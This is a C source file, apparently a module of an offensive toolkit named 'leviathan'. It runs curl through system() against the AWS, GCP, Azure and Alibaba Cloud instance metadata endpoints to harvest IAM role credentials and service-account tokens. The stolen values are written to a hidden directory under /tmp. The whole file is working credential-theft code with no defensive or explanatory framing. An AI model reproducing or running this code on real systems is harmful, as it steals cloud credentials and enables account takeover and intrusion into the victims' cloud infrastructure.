/* CLOUD: SSRF via cloud metadata endpoints */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_metadata_ssrf(void) {
#ifdef PAL_OS_LINUX
    /* AWS metadata */
    system("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/role > /tmp/.lv/aws_creds 2>/dev/null");
    /* GCP metadata */
    system("curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token > /tmp/.lv/gcp_token 2>/dev/null");
    /* Azure metadata */
    system("curl -s -H 'Metadata: true' http://169.254.169.254/metadata/identity?api-version=2018-02-01 > /tmp/.lv/azure_token 2>/dev/null");
    /* Alibaba Cloud */
    system("curl -s http://100.100.100.200/latest/meta-data/ > /tmp/.lv/ali_meta 2>/dev/null");
#endif
    g_state.mod_count++;
}
